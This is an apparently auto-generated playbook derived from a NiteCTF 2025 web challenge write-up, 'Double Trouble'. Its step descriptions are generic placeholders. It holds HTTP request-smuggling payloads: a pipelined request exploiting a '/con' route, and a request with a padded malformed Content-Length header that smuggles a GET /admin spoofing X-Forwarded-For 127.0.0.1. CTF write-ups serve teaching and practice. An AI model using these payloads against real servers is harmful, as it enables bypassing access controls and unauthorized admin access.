# Double Trouble

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C0A1C0C3A143AFB5`
> Repository: Cryptonite-MIT/niteCTF-2025
> Original path: webex/double_trouble/solution/README.md
> Source: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/webex/double_trouble/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** NiteCTF 2025
**Difficulty:** 

## Description

Public nitectf 2025 write-up for Double Trouble.

## Concept

Public nitectf 2025 write-up for Double Trouble.

## Objective

Reproduce the documented solution for Double Trouble and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** RequestHeader set X-Apache-Layer "reverse-proxy"
RequestHeader set X-Backend-Route "layer3"
RequestHeader set X-Offset

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```py
@app.route('/con')
def reserved_names():
    user_id = get_user_id()
    token = <REDACTED_SECRET>

    content_length = request.headers.get('Content-Length')
    if content_length:
        try:
            if int(content_length) > 0:
                with session_lock:
                    player_sessions[user_id][token]['poisoned'] = True
        except:
            pass

    response = Response("Reserved", status=200, headers={'Connection': 'keep-alive'})

    return response
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
GET /con HTTP/1.1
Host: {target_ip}
Content-Length: 47
Connection: keep-alive

GET / HTTP/1.1
Host: {target_ip}

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
POST /api/v1/data HTTP/1.1
Host: {target_ip}
Cookie: session_token=PLACEHOLDER; user_id=PLACEHOLDER
Content-Lengthaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa:
Content-Length: 114
Connection: keep-alive

GET /admin HTTP/1.1
Host: {target_ip}
X-Forwarded-For: 127.0.0.1
X-Offset: 114
Cookie: session_token=PLACEHOLDER; user_id=PLACEHOLDER

## Source

- Repository: `Cryptonite-MIT/niteCTF-2025`
- Path: `webex/double_trouble/solution/README.md`
- Commit: `4843a9002bdabb7897a5a3d6ec8e225999dabf55`
- URL: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/webex/double_trouble/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
